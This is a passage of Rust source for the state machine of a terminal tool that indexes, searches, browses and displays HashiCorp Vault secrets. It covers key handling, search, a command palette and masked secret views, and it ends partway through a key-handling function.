//! Application state machine. `update` is pure with respect to I/O: it
//! returns [`Effect`]s that the runtime executes (send to worker, copy, save).

use std::collections::{BTreeSet, HashMap, HashSet};
use std::path::PathBuf;
use std::sync::Arc;
use std::time::{Duration, Instant, SystemTime};

use crossterm::event::{KeyCode, KeyEvent, KeyModifiers};
use secrecy::{ExposeSecret, SecretString};

use crate::index::crawler::Progress;
use crate::index::{Index, Node, NodeKind, Scope, SecretEntry, diff_counts};
use crate::input::{self, Edit, Input};
use crate::keymap::{Action as KeyAction, Context, Keymap};
use crate::logging::LogBuffer;
use crate::search::{Hit, Narrowing, Searcher};
use crate::share::{self, Format, WebUi};
use crate::target::{self, Target};
use crate::vault::{
    CLEARTEXT_WARNING, RequestStats, SecretData, SecretMeta, TokenInfo, VaultError,
    is_cleartext_remote,
};
use crate::worker::{AppEvent, Command};

const FLASH_FOR: Duration = Duration::from_secs(4);
/// How long the cursor rests on a secret before the preview fetches its metadata, so
/// scrolling through a list sends nothing.
pub const PREVIEW_DELAY: Duration = Duration::from_millis(300);
/// Rows of context kept visible around the cursor while scrolling a list (as in tkt).
pub const SCROLL_MARGIN: usize = 2;

#[derive(Debug)]
pub enum Action {
    Key(KeyEvent),
    /// Bracketed paste: the whole text at once.
    Paste(String),
    Event(AppEvent),
    Tick,
}

#[derive(Debug)]
pub enum Effect {
    Send(Command),
    Copy {
        value: SecretString,
        what: String,
        sensitive: bool,
    },
    SaveCache,
    SwitchProfile(usize),
    /// Open a URL in the default browser.
    OpenUrl(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mode {
    Search,
    Browse,
    Detail,
}

/// Where keys go in search mode.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Focus {
    /// Printable keys edit the query.
    Query,
    /// Keys are commands on the results (`[keys.list]`).
    Results,
}

/// Measurements only the renderer knows, read by the next key press: how far a page
/// goes, and how far the help scrolls.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Viewport {
    /// Rows of the search results or the directory listing.
    pub list_height: usize,
    /// Rows of the field table of an open secret.
    pub detail_height: usize,
    /// Rows of the palette's list.
    pub picker_height: usize,
    /// Rows of the help popup's body, and the lines it has.
    pub help_height: usize,
    pub help_lines: usize,
    /// Rows of the log panel's body, and the lines it has.
    pub log_height: usize,
    pub log_lines: usize,
}

impl Default for Viewport {
    fn default() -> Self {
        Self {
            list_height: 10,
            detail_height: 10,
            picker_height: 10,
            help_height: 10,
            help_lines: 0,
            log_height: 10,
            log_lines: 0,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum TokenState {
    Checking,
    Valid {
        name: String,
        expires_at: Option<Instant>,
    },
    Invalid(String),
    /// vlt has no token for this server, so it sent none: why, and what to do.
    Missing(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CrawlState {
    Idle,
    Running(Progress),
}

/// The log panel's scroll position.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct LogPanel {
    pub scroll: usize,
    /// Stay on the newest line as lines arrive.
    pub follow: bool,
}

/// How the last finished crawl went.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct CrawlSummary {
    pub took: Duration,
    pub dirs: usize,
    pub ok: bool,
}

#[derive(Debug, Clone)]
pub struct Flash {
    pub text: String,
    pub error: bool,
    pub at: Instant,
}

#[derive(Debug, Default)]
pub struct Browse {
    pub mount: Option<String>,
    /// `""` or ending with `/`.
    pub dir: String,
    pub nodes: Vec<Node>,
    pub state: Cursor,
}

#[derive(Debug)]
pub enum DetailState {
    Loading,
    Loaded(SecretData),
    Failed(VaultError),
}

/// A search selection remembered across an edit of `paths`.
struct Kept {
    idx: usize,
    path: String,
}

#[derive(Debug)]
pub struct Detail {
    pub entry: SecretEntry,
    pub generation: u64,
    pub state: DetailState,
    pub table: Cursor,
    pub revealed: BTreeSet<usize>,
    /// Opened from a pasted path the index does not have: added if the read works.
    pub unindexed: bool,
    /// Shown as a JSON or YAML document instead of the field table.
    pub view: Option<Format>,
    /// Lines the document is scrolled by.
    pub doc_scroll: usize,
}

impl Detail {
    /// The secret as the document of its view; unrevealed values are masked unless
    /// `everything`.
    pub fn document(&self, everything: bool) -> Option<SecretString> {
        let (DetailState::Loaded(data), Some(format)) = (&self.state, self.view) else {
            return None;
        };
        Some(share::document(&data.fields, format, |i| {
            everything || self.revealed.contains(&i)
        }))
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PaletteCmd {
    Open,
    BrowseHere,
    CopyPath,
    Refresh,
    Go,
    /// Anything a key does, run from the palette.
    Key(KeyAction),
    SwitchProfile(usize),
    Help,
    Quit,
}

#[derive(Debug, Clone)]
pub struct PaletteItem {
    pub label: String,
    pub cmd: PaletteCmd,
}

#[derive(Debug, Default)]
pub struct Palette {
    pub query: Input,
    pub items: Vec<PaletteItem>,
    /// Indices into `items` matching `query`, best first.
    pub filtered: Vec<usize>,
    pub state: Cursor,
}

pub struct App {
    pub profiles: Vec<String>,
    pub active_profile: usize,
    pub addr: String,
    /// The profile's Vault namespace, for UI URLs and commands.
    pub namespace: Option<String>,
    /// The server's web UI, for the links to it; Vault 1.15+ until the server says.
    pub web_ui: WebUi,
    /// The profile's accent colour, in place of Vault's yellow.
    pub accent: Option<ratatui::style::Color>,
    /// Set by `--path`: nothing outside it is opened or browsed.
    pub scope: Option<Scope>,
    pub refresh_every: Duration,
    /// Set by `--offline`: the saved index is used as it is, and only `^R` crawls.
    pub offline: bool,

    /// Shared so the runtime can hand a snapshot to the cache writer without a copy;
    /// mutate through `Arc::make_mut`.
    pub index: Arc<Index>,
    /// Full paths, parallel to `index.entries`; the search haystack.
    pub paths: Vec<String>,
    searcher: Searcher,
    search_memo: Narrowing,
    pub query: Input,
    pub hits: Vec<Hit>,
    pub search_state: Cursor,
    /// Whether keys edit the query or act on the results (search mode only).
    pub focus: Focus,

    pub browse: Browse,
    pub detail: Option<Detail>,
    pub mode: Mode,
    return_mode: Mode,
    pub palette: Option<Palette>,
    /// Whether the results and the browser show the preview pane.
    pub preview: bool,
    /// Metadata fetched for the preview, by secret.
    pub metadata: HashMap<SecretEntry, Result<SecretMeta, VaultError>>,
    meta_pending: HashSet<SecretEntry>,
    /// The secret under the cursor and when its metadata is due.
    hover: Option<(SecretEntry, Instant)>,
    /// The `:` prompt's text, while it is open.
    pub prompt: Option<Input>,
    /// The help popup, scrolled by this many lines.
    pub help: Option<usize>,
    /// The log panel, while it is open.
    pub log_panel: Option<LogPanel>,
    /// Recent log lines, filled by the logging layer; the panel reads them.
    pub log: LogBuffer,
    pub log_path: Option<PathBuf>,
    /// Requests sent to Vault, counted by the client; the panel reads them.
    pub requests: Arc<RequestStats>,
    pub keymap: Keymap,
    /// What the last frame measured, for paging and scrolling.
    pub viewport: Viewport,

    pub token: TokenState,
    pub crawl: CrawlState,
    pub crawl_error: Option<String>,
    pub last_crawl_summary: Option<CrawlSummary>,
    last_crawl: Option<Instant>,
    pub flash: Option<Flash>,
    generation: u64,
    pub should_quit: bool,
    /// Set when a tick changed what the screen shows; see `take_redraw`.
    redraw: bool,
}

impl App {
    pub fn new(
        profiles: Vec<String>,
        active_profile: usize,
        addr: String,
        refresh_every: Duration,
        cached: Option<Index>,
        offline: bool,
    ) -> (Self, Vec<Effect>) {
        // A saved index younger than the refresh interval is as good as a fresh
        // crawl, so starting vlt often does not re-list the whole Vault each time.
        // Offline skips the crawl whenever there is an index to show instead.
        let cached_age = cached
            .as_ref()
            .and_then(|index| index.indexed_at)
            .and_then(|t| SystemTime::now().duration_since(t).ok());
        let crawl_now = match cached_age {
            _ if cached.is_none() => true,
            _ if offline => false,
            Some(age) => age >= refresh_every,
            None => true,
        };
        let mut app = Self {
            profiles,
            active_profile,
            addr,
            namespace: None,
            web_ui: WebUi::default(),
            accent: None,
            scope: None,
            refresh_every,
            offline,
            index: Arc::default(),
            paths: Vec::new(),
            searcher: Searcher::default(),
            search_memo: Narrowing::default(),
            query: Input::default(),
            hits: Vec::new(),
            search_state: Cursor::default(),
            focus: Focus::Query,
            browse: Browse::default(),
            detail: None,
            mode: Mode::Search,
            return_mode: Mode::Search,
            palette: None,
            preview: false,
            metadata: HashMap::new(),
            meta_pending: HashSet::new(),
            hover: None,
            prompt: None,
            help: None,
            log_panel: None,
            log: LogBuffer::default(),
            log_path: None,
            requests: Arc::default(),
            keymap: Keymap::default(),
            viewport: Viewport::default(),
            token: TokenState::Checking,
            crawl: CrawlState::Idle,
            crawl_error: None,
            last_crawl_summary: None,
            last_crawl: None,
            flash: None,
            generation: 0,
            should_quit: false,
            redraw: false,
        };
        if is_cleartext_remote(&app.addr) {
            app.flash(CLEARTEXT_WARNING, true);
        }
        app.install_index(cached.unwrap_or_default());
        let mut effects = vec![
            Effect::Send(Command::CheckToken),
            Effect::Send(Command::DetectWebUi),
        ];
        if crawl_now {
            effects.extend(app.start_crawl(false));
        } else if let Some(age) = cached_age {
            // Count the refresh interval from when the saved index was built,
            // so the background crawl comes when that index goes stale.
            app.last_crawl = Instant::now().checked_sub(age).or(Some(Instant::now()));
        }
        (app, effects)
    }

    fn ui_url(&self, target: &Target) -> String {
        share::ui_url(&self.addr, target, self.namespace.as_deref(), self.web_ui)
    }

    /// Confines the session to `scope`; the browser starts at its first root.
    pub fn set_scope(&mut self, scope: Scope) {
        let root = &scope.roots()[0];
        self.browse.mount = Some(root.mount.clone());
        self.browse.dir = root.dir.clone();
        self.refresh_browse(None);
        self.scope = Some(scope);
    }

    /// Whether `path` in `mount` may be opened; flashes why not.
    fn allowed(&mut self, mount: &str, path: &str) -> bool {
        match &self.scope {
            Some(scope) if !scope.contains(mount, path) => {
                let label = scope.label();
                self.flash(format!("Outside --path {label}"), true);
                false
            }
            _ => true,
        }
    }

    // ---------------------------------------------------------------- queries

    pub fn profile_name(&self) -> &str {
        &self.profiles[self.active_profile]
    }

    pub fn is_stale(&self) -> bool {
        self.index
            .indexed_at
            .and_then(|t| SystemTime::now().duration_since(t).ok())
            .is_none_or(|age| age > self.refresh_every)
    }

    fn selected_hit_entry(&self) -> Option<&SecretEntry> {
        let hit = self.hits.get(self.search_state.selected()?)?;
        self.index.entries.get(hit.idx)
    }

    fn selected_node(&self) -> Option<&Node> {
        self.browse.nodes.get(self.browse.state.selected()?)
    }

    /// The secret the current view points at, if any.
    pub fn current_entry(&self) -> Option<SecretEntry> {
        match self.mode {
            Mode::Search => self.selected_hit_entry().cloned(),
            Mode::Browse => {
                let node = self
                    .selected_node()
                    .filter(|n| n.kind == NodeKind::Secret)?;
                Some(SecretEntry {
                    mount: self.browse.mount.clone()?,
                    path: format!("{}{}", self.browse.dir, node.name),
                })
            }
            Mode::Detail => self.detail.as_ref().map(|d| d.entry.clone()),
        }
    }

    /// Path of whatever is selected (secret or directory), for copying.
    fn current_path(&self) -> Option<String> {
        if let Some(entry) = self.current_entry() {
            return Some(entry.full_path());
        }
        let node = self.selected_node().filter(|_| self.mode == Mode::Browse)?;
        Some(match &self.browse.mount {
            None => format!("{}/", node.name),
            Some(m) => format!("{m}/{}{}/", self.browse.dir, node.name),
        })
    }

    // ---------------------------------------------------------------- update

    pub fn update(&mut self, action: Action) -> Vec<Effect> {
        match action {
            Action::Tick => self.on_tick(),
            Action::Event(event) => self.on_event(event),
            Action::Key(key) => self.on_key(key),
            Action::Paste(text) => self.on_paste(&text),
        }
    }

    pub fn flash(&mut self, text: impl Into<String>, error: bool) {
        self.flash = Some(Flash {
            text: text.into(),
            error,
            at: Instant::now(),
        });
    }

    /// Whether a tick since the last call changed what the screen shows, so the
    /// event loop can skip frames for ticks that changed nothing. Other actions
    /// always redraw and do not set it.
    pub fn take_redraw(&mut self) -> bool {
        std::mem::take(&mut self.redraw)
    }

    fn on_tick(&mut self) -> Vec<Effect> {
        if self
            .flash
            .as_ref()
            .is_some_and(|f| f.at.elapsed() > FLASH_FOR)
        {
            self.flash = None;
            self.redraw = true;
        }
        let mut effects = self.preview_fetch(Instant::now());
        let due = self
            .last_crawl
            .is_none_or(|t| t.elapsed() >= self.refresh_every);
        if due
            && !self.offline
            && self.crawl == CrawlState::Idle
            && matches!(self.token, TokenState::Valid { .. })
        {
            effects.extend(self.start_crawl(false));
        }
        // A metadata fetch marks the preview loading; a crawl shows its progress.
        if !effects.is_empty() {
            self.redraw = true;
        }
        effects
    }

    /// The secret the preview shows, when it is visible.
    pub fn preview_entry(&self) -> Option<SecretEntry> {
        let listing = matches!(self.mode, Mode::Search | Mode::Browse);
        self.current_entry().filter(|_| self.preview && listing)
    }

    /// Fetch the previewed secret's metadata once the cursor has rested on it.
    fn preview_fetch(&mut self, now: Instant) -> Vec<Effect> {
        let Some(entry) = self.preview_entry() else {
            self.hover = None;
            return Vec::new();
        };
        if self.metadata.contains_key(&entry) || self.meta_pending.contains(&entry) {
            return Vec::new();
        }
        match &self.hover {
            Some((hovered, due)) if *hovered == entry => {
                if now < *due {
                    return Vec::new();
                }
            }
            _ => {
                self.hover = Some((entry, now + PREVIEW_DELAY));
                return Vec::new();
            }
        }
        self.hover = None;
        self.meta_pending.insert(entry.clone());
        vec![Effect::Send(Command::ReadMetadata(entry))]
    }

    /// Re-index, and re-read the open secret so the screen matches Vault. Shared by
    /// the `^R` key and the palette entry so the two cannot drift apart.
    fn refresh(&mut self) -> Vec<Effect> {
        let mut effects = self.start_crawl(true);
        if let Some(entry) = self
            .detail
            .as_ref()
            .filter(|_| self.mode == Mode::Detail)
            .map(|d| d.entry.clone())
        {
            effects.extend(self.open_entry(entry));
        }
        effects
    }

    fn start_crawl(&mut self, manual: bool) -> Vec<Effect> {
        if let CrawlState::Running(_) = self.crawl {
            if manual {
                self.flash("Already indexing…", false);
            }
            return Vec::new();
        }
        self.crawl = CrawlState::Running(Progress::default());
        self.last_crawl = Some(Instant::now());
        let mut effects = Vec::new();
        if manual {
            self.metadata.clear();
            effects.push(Effect::Send(Command::ReloadToken));
            effects.push(Effect::Send(Command::CheckToken));
        }
        effects.push(Effect::Send(Command::Crawl));
        effects
    }

    fn on_event(&mut self, event: AppEvent) -> Vec<Effect> {
        match event {
            AppEvent::Token(Ok(TokenInfo { display_name, ttl })) => {
                self.token = TokenState::Valid {
                    name: display_name,
                    expires_at: ttl.map(|t| Instant::now() + t),
                };
            }
            AppEvent::Token(Err(VaultError::NoToken(why))) => self.token = TokenState::Missing(why),
            AppEvent::Token(Err(e)) => self.token = TokenState::Invalid(e.to_string()),
            AppEvent::WebUi(ui) => self.web_ui = ui,
            AppEvent::CrawlProgress(p) => {
                if let CrawlState::Running(_) = self.crawl {
                    self.crawl = CrawlState::Running(p);
                }
            }
            AppEvent::CrawlBatch(entries) => self.merge_crawl_batch(entries),
            AppEvent::CrawlDone(Ok(index)) => {
                self.finish_crawl(true);
                self.crawl_error = None;
                // Versions may have moved since the previews were fetched, and a
                // background crawl is the only refresh most sessions ever see.
                self.metadata.clear();
                self.replace_index(index);
                return vec![Effect::SaveCache];
            }
            AppEvent::CrawlDone(Err(e)) => {
                self.finish_crawl(false);
                if e == VaultError::Unauthenticated {
                    self.token = TokenState::Invalid(e.to_string());
                }
                self.flash(format!("Indexing failed: {e}"), true);
                self.crawl_error = Some(e.to_string());
            }
            AppEvent::Secret {
                generation,
                entry,
                result,
            } => return self.on_secret(generation, entry, result),
            AppEvent::Metadata { entry, result } => {
                self.meta_pending.remove(&entry);
                if result == Err(VaultError::Unauthenticated) {
                    self.token = TokenState::Invalid(VaultError::Unauthenticated.to_string());
                }
                self.metadata.insert(entry, result);
            }
        }
        Vec::new()
    }

    /// Add secrets a running first crawl has found so far, so they are
    /// searchable now. Ignored once a finished index exists (a saved one, or an
    /// earlier crawl), which stays in place until `CrawlDone` replaces it: the
    /// final result is authoritative either way. A partial index keeps
    /// `indexed_at` unset, so it never counts as a finished one.
    fn merge_crawl_batch(&mut self, entries: Vec<SecretEntry>) {
        if !matches!(self.crawl, CrawlState::Running(_)) || self.index.indexed_at.is_some() {
            return;
        }
        let index = Arc::make_mut(&mut self.index);
        index.entries.extend(entries);
        index.entries.sort_unstable();
        index.entries.dedup();
        self.reindex_paths();
    }

    fn finish_crawl(&mut self, ok: bool) {
        if let (CrawlState::Running(p), Some(started)) = (self.crawl, self.last_crawl) {
            self.last_crawl_summary = Some(CrawlSummary {
                took: started.elapsed(),
                dirs: p.dirs,
                ok,
            });
        }
        self.crawl = CrawlState::Idle;
    }

    fn on_secret(
        &mut self,
        generation: u64,
        entry: SecretEntry,
        result: Result<SecretData, VaultError>,
    ) -> Vec<Effect> {
        let Some(detail) = self.detail.as_mut().filter(|d| d.generation == generation) else {
            return Vec::new(); // stale response for a view we already left
        };
        match result {
            Ok(data) => {
                detail.table.select((!data.fields.is_empty()).then_some(0));
                // The secret moved past the version the preview last saw: drop the
                // stale metadata so the preview fetches it again.
                if let (Some(Ok(meta)), Some(read)) = (self.metadata.get(&entry), data.version)
                    && meta.current_version.is_some_and(|seen| seen < read)
                {
                    self.metadata.remove(&entry);
                }
                detail.state = DetailState::Loaded(data);
                if std::mem::take(&mut detail.unindexed)
                    && let Some(at) = Arc::make_mut(&mut self.index).insert(entry)
                {
                    self.paths_inserted(at);
                    self.flash("This secret was not indexed yet: added", false);
                    return vec![Effect::SaveCache];
                }
                Vec::new()
            }
            Err(VaultError::NotFound) => {
                detail.state = DetailState::Failed(VaultError::NotFound);
                if let Some(at) = Arc::make_mut(&mut self.index).remove(&entry) {
                    self.paths_removed(at);
                    self.flash("Secret no longer exists; removed from the index", true);
                    return vec![Effect::SaveCache];
                }
                Vec::new()
            }
            Err(e) => {
                if e == VaultError::Unauthenticated {
                    self.token = TokenState::Invalid(e.to_string());
                }
                detail.state = DetailState::Failed(e);
                Vec::new()
            }
        }
    }

    // ---------------------------------------------------------------- index

    fn install_index(&mut self, index: Index) {
        self.index = Arc::new(index);
        self.reindex_paths();
    }

    /// Swap in a fresh index, keeping the user's place and reporting changes.
    fn replace_index(&mut self, index: Index) {
        let had_index = self.index.indexed_at.is_some();
        let (added, removed) = diff_counts(&self.index.entries, &index.entries);
        if had_index && (added > 0 || removed > 0) {
            self.flash(format!("Index updated: +{added} −{removed}"), false);
        }
        if added == 0 && removed == 0 {
            // Same secrets (both lists are sorted and unique), so `paths`, the hits
            // and the search selection stay valid; only the browser can differ,
            // through the unlisted directories.
            self.index = Arc::new(index);
            let keep_node = self.selected_node().cloned();
            self.refresh_browse(keep_node.as_ref());
        } else {
            self.install_index(index);
        }
    }

    /// Rebuild the search and browse listings after the index changed, keeping
    /// the selected secret (or node) rather than the selected row.
    fn reindex_paths(&mut self) {
        // The hits index into `paths`, not into the (already changed) index,
        // so read the selection from `paths` before replacing it.
        let keep_hit = self
            .search_state
            .selected()
            .and_then(|i| self.hits.get(i))
            .and_then(|h| self.paths.get(h.idx))
            .cloned();
        let keep_node = self.selected_node().cloned();
        self.paths = self.index.full_paths();
        self.search_memo = Narrowing::default();
        self.run_search(keep_hit.as_deref());
        self.refresh_browse(keep_node.as_ref());
    }

    /// The index gained the entry at `at`: add its path at the same position
    /// instead of rebuilding every path, and keep the selection on its secret.
    fn paths_inserted(&mut self, at: usize) {
        let keep = self.selection_before_edit();
        let path = self.index.entries[at].full_path();
        self.paths.insert(at, path);
        self.after_paths_edit(
            keep,
            |old| Some(old + usize::from(old >= at)),
            |hits| {
                hits.insert(at, Hit { idx: at, score: 0 });
                for h in &mut hits[at + 1..] {
                    h.idx += 1;
                }
            },
        );
    }

    /// The index lost the entry that was at `at`: the mirror of `paths_inserted`.
    fn paths_removed(&mut self, at: usize) {
        let keep = self.selection_before_edit();
        self.paths.remove(at);
        self.after_paths_edit(
            keep,
            |old| (old != at).then(|| old - usize::from(old > at)),
            |hits| {
                hits.remove(at);
                for h in &mut hits[at..] {
                    h.idx -= 1;
                }
            },
        );
    }

    /// The selected hit (its index into `paths` and its path) and the selected
    /// browse node, read before `paths` changes.
    fn selection_before_edit(&self) -> Option<Kept> {
        let idx = self
            .search_state
            .selected()
            .and_then(|i| self.hits.get(i))?
            .idx;
        Some(Kept {
            idx,
            path: self.paths[idx].clone(),
        })
    }

    /// Bring hits and listings in line with an edited `paths`. With an empty
    /// query the hits are every path in order, so they are patched by `patch`
    /// and the selection follows its secret to `moved(old idx)`, or stays on its
    /// row when that is `None` (the secret is gone); otherwise the
    /// query is searched again, as a changed haystack can change any score.
    fn after_paths_edit(
        &mut self,
        keep: Option<Kept>,
        moved: impl Fn(usize) -> Option<usize>,
        patch: impl FnOnce(&mut Vec<Hit>),
    ) {
        let keep_node = self.selected_node().cloned();
        self.search_memo = Narrowing::default();
        if self.query.value().trim().is_empty() {
            let row = self.search_state.selected().unwrap_or(0);
            patch(&mut self.hits);
            let pos = keep.and_then(|k| moved(k.idx)).unwrap_or(row);
            let len = self.hits.len();
            self.search_state
                .select((len > 0).then(|| pos.min(len - 1)));
        } else {
            self.run_search(keep.as_ref().map(|k| k.path.as_str()));
        }
        self.refresh_browse(keep_node.as_ref());
    }

    /// Re-run the query. With `keep`, select that path's hit, or stay on the
    /// same row when it is gone; without it, select the top hit.
    fn run_search(&mut self, keep: Option<&str>) {
        let row = self.search_state.selected().unwrap_or(0);
        self.hits =
            self.searcher
                .search_narrowing(self.query.value(), &self.paths, &mut self.search_memo);
        let pos = match keep {
            None => 0,
            Some(path) => self
                .hits
                .iter()
                .position(|h| self.paths[h.idx] == path)
                .unwrap_or(row),
        };
        let len = self.hits.len();
        self.search_state
            .select((len > 0).then(|| pos.min(len - 1)));
    }

    fn refresh_browse(&mut self, select: Option<&Node>) {
        self.browse.nodes = self
            .index
            .children(self.browse.mount.as_deref(), &self.browse.dir);
        let pos = select.and_then(|node| self.browse.nodes.iter().position(|n| n == node));
        let pos = pos.unwrap_or_else(|| self.browse.state.selected().unwrap_or(0));
        let len = self.browse.nodes.len();
        self.browse
            .state
            .select((len > 0).then(|| pos.min(len - 1)));
    }

    // ---------------------------------------------------------------- navigation

    fn open_entry(&mut self, entry: SecretEntry) -> Vec<Effect> {
        self.generation += 1;
        if self.mode != Mode::Detail {
            self.return_mode = self.mode;
        }
        self.detail = Some(Detail {
            entry: entry.clone(),
            generation: self.generation,
            state: DetailState::Loading,
            table: Cursor::default(),
            revealed: BTreeSet::new(),
            unindexed: false,
            view: None,
            doc_scroll: 0,
        });
        self.mode = Mode::Detail;
        vec![Effect::Send(Command::ReadSecret {
            generation: self.generation,
            entry,
        })]
    }

    fn close_detail(&mut self) {
        self.detail = None; // drops (and zeroizes) the secret values
        self.mode = self.return_mode;
    }

    fn browse_to(&mut self, entry: &SecretEntry) {
        self.browse.mount = Some(entry.mount.clone());
        self.browse.dir = entry.parent_dir().to_owned();
        self.mode = Mode::Browse;
        self.refresh_browse(Some(&Node {
            kind: NodeKind::Secret,
            name: entry.name().to_owned(),
        }));
    }

    fn browse_open(&mut self) -> Vec<Effect> {
        let Some(node) = self.selected_node().cloned() else {
            return Vec::new();
        };
        match node.kind {
            NodeKind::Dir => {
                match &self.browse.mount {
                    None => self.browse.mount = Some(node.name),
                    Some(_) => self.browse.dir = format!("{}{}/", self.browse.dir, node.name),
                }
                self.browse.state.select(Some(0));
                self.refresh_browse(None);
                Vec::new()
            }
            NodeKind::Unlisted => {
                self.flash("No list permission on this directory", true);
                Vec::new()
            }
            NodeKind::Secret => self
                .current_entry()
                .map(|e| self.open_entry(e))
                .unwrap_or_default(),
        }
    }

    fn browse_up(&mut self) {
        let Some(mount) = self.browse.mount.clone() else {
            return;
        };
        if let Some(scope) = &self.scope
            && scope.is_root(&mount, &self.browse.dir)
        {
            let label = scope.label();
            self.flash(format!("Top of --path {label}"), false);
            return;
        }
        let came_from = if self.browse.dir.is_empty() {
            self.browse.mount = None;
            mount
        } else {
            let trimmed = self.browse.dir.trim_end_matches('/');
            let (parent, name) = trimmed
                .rsplit_once('/')
                .map_or(("", trimmed), |(p, n)| (p, n));
            let name = name.to_owned();
            self.browse.dir = if parent.is_empty() {
                String::new()
            } else {
                format!("{parent}/")
            };
            name
        };
        self.refresh_browse(Some(&Node {
            kind: NodeKind::Dir,
            name: came_from,
        }));
    }

    /// What the view points at for copying or opening: a secret, else the selected
    /// directory (or the mount list's selected mount).
    fn current_target(&self) -> Option<Target> {
        if let Some(entry) = self.current_entry() {
            return Some(Target::Secret(entry));
        }
        let node = self.selected_node().filter(|_| self.mode == Mode::Browse)?;
        Some(match &self.browse.mount {
            None => Target::Dir {
                mount: node.name.clone(),
                dir: String::new(),
            },
            Some(m) => Target::Dir {
                mount: m.clone(),
                dir: format!("{}{}/", self.browse.dir, node.name),
            },
        })
    }

    fn copy_path(&mut self) -> Vec<Effect> {
        match self.current_path() {
            Some(path) => vec![Effect::Copy {
                what: "path".into(),
                value: SecretString::from(path),
                sensitive: false,
            }],
            None => Vec::new(),
        }
    }

    fn copy_field(&mut self) -> Vec<Effect> {
        let Some(detail) = &self.detail else {
            return Vec::new();
        };
        let DetailState::Loaded(data) = &detail.state else {
            return Vec::new();
        };
        let Some((key, value)) = detail.table.selected().and_then(|i| data.fields.get(i)) else {
            return Vec::new();
        };
        vec![Effect::Copy {
            what: key.clone(),
            value: SecretString::from(value.expose_secret().to_owned()),
            sensitive: true,
        }]
    }

    // ---------------------------------------------------------------- keys

    fn on_key(&mut self, key: KeyEvent) -> Vec<Effect> {
        if key.modifiers.contains(KeyModifiers::CONTROL) && key.code == KeyCode::Char('c') {
            self.should_quit = true;
            return Vec::new();
        }
        if self.log_panel.is_some() {
            self.on_log_key(key);
            return Vec::new();
        }
        if self.help.is_some() {
            self.on_help_key(key);
            return Vec::new();
        }
        if self.prompt.is_some() {
            return self.on_prompt_key(key);
        }
        if self.palette.is_some() {
            return self.on_palette_key(key);
        }
        match self.mode {
            Mode::Search if self.focus == Focus::Query => self.on_query_key(key),
            Mode::Search | Mode::Browse => match self.keymap.action_for(Context::List, key) {
                Some(action) => self.on_list_action(action),
                None => Vec::new(),
            },
            Mode::Detail => match self.keymap.action_for(Context::Detail, key) {
                Some(action) => self.on_detail_action(action),
                None => Vec::new(),
            },
        }
    }

    /// Actions bound in [`Context::Global`], reachable from every screen.
    fn on_global_action(&mut self, action: KeyAction) -> Vec<Effect> {
        match action {
            KeyAction::Quit => self.should_quit = true,
            KeyAction::Help => self.help = Some(0),
            KeyAction::Log => self.open_log(),
            KeyAction::Palette => self.open_palette(),
            KeyAction::Refresh => return self.refresh(),
            KeyAction::CopyPath => return self.copy_path(),
            KeyAction::Go => self.prompt = Some(Input::default()),
            KeyAction::CopyCommand => {
                if let Some(target) = self.current_target() {
                    let cmd = share::command(&target, self.namespace.as_deref());
                    return copy("command", cmd);
                }
            }
            KeyAction::CopyUrl => {
                if let Some(target) = self.current_target() {
                    return copy("URL", self.ui_url(&target));
                }
            }
            KeyAction::OpenBrowser => {
                if let Some(target) = self.current_target() {
                    return vec![Effect::OpenUrl(self.ui_url(&target))];
                }
            }
            _ => {}
        }
        Vec::new()
    }

    /// A paste goes into the text field that has the focus. Elsewhere it opens the `:`
    /// prompt with the text, rather than running a command for every character.
    fn on_paste(&mut self, text: &str) -> Vec<Effect> {
        let text = text.replace(['\r', '\n'], " ");
        if let Some(prompt) = self.prompt.as_mut() {
            input::insert(prompt, &text);
        } else if let Some(mut palette) = self.palette.take() {
            input::insert(&mut palette.query, &text);
            self.filter_palette(&mut palette);
            self.palette = Some(palette);
        } else if self.help.is_some() || self.log_panel.is_some() {
            // The popups have nothing to paste into.
        } else if self.mode == Mode::Search && self.focus == Focus::Query {
            input::insert(&mut self.query, &text);
            self.run_search(None);
        } else {
            self.prompt = Some(Input::from(text.trim()));
        }
        Vec::new()
    }

    fn on_prompt_key(&mut self, key: KeyEvent) -> Vec<Effect> {
        let Some(prompt) = self.prompt.as_mut() else {
            return Vec::new();
        };
        if input::edit(prompt, key) != Edit::Ignored {
            return Vec::new();
        }
        match key.code {
            KeyCode::Esc => self.prompt = None,
            KeyCode::Enter => {
                let input = prompt.value_and_reset();
                self.prompt = None;
                return self.go(&input);
            }
            _ => {}
        }
        Vec::new()
    }

    /// Open whatever `input` points at, indexed or not.
    fn go(&mut self, input: &str) -> Vec<Effect> {
        match target::parse(input, &*self.index) {
            None if input.trim().is_empty() => Vec::new(),
            None => {
                self.flash(format!("Not a Vault path: {}", input.trim()), true);
                Vec::new()
            }
            Some(Target::Secret(entry)) if !self.allowed(&entry.mount, &entry.path) => Vec::new(),
            Some(Target::Dir { mount, dir }) if !self.allowed(&mount, &dir) => Vec::new(),
            Some(Target::Secret(entry)) => {
                let unindexed = self.index.entries.binary_search(&entry).is_err();
                if self.mode == Mode::Search {
                    self.focus = Focus::Results;
                }
                let effects = self.open_entry(entry);
                if let Some(detail) = self.detail.as_mut() {
                    detail.unindexed = unindexed;
                }
                effects
            }
            Some(Target::Dir { mount, dir }) => {
                self.detail = None;
                self.browse.mount = Some(mount);
                self.browse.dir = dir;
                self.mode = Mode::Browse;
                self.browse.state.select(Some(0));
                self.refresh_browse(None);
                if self.browse.nodes.is_empty() {
                    self.flash("Nothing indexed there (^R re-indexes)", true);
                }
                Vec::new()
            }
        }
    }

    /// The search query has the focus: printable keys edit it, and only bindings on
    /// other keys (arrows, `enter`, `ctrl-…`) apply.
    fn on_query_key(&mut self, key: KeyEvent) -> Vec<Effect> {
        match input::edit(&mut self.query, key) {
            Edit::Changed => {
                self.run_search(None);
                return Vec::new();
            }
            Edit::Kept => return Vec::new(),
            Edit::Ignored => {}
        }
        if key.code == KeyCode::Esc {
            self.focus = Focus::Results;
            return Vec::new();
        }
        match self.keymap.action_in_text(Context::List, key) {
            Some(KeyAction::Parent | KeyAction::Back | KeyAction::Search) | None => Vec::new(),
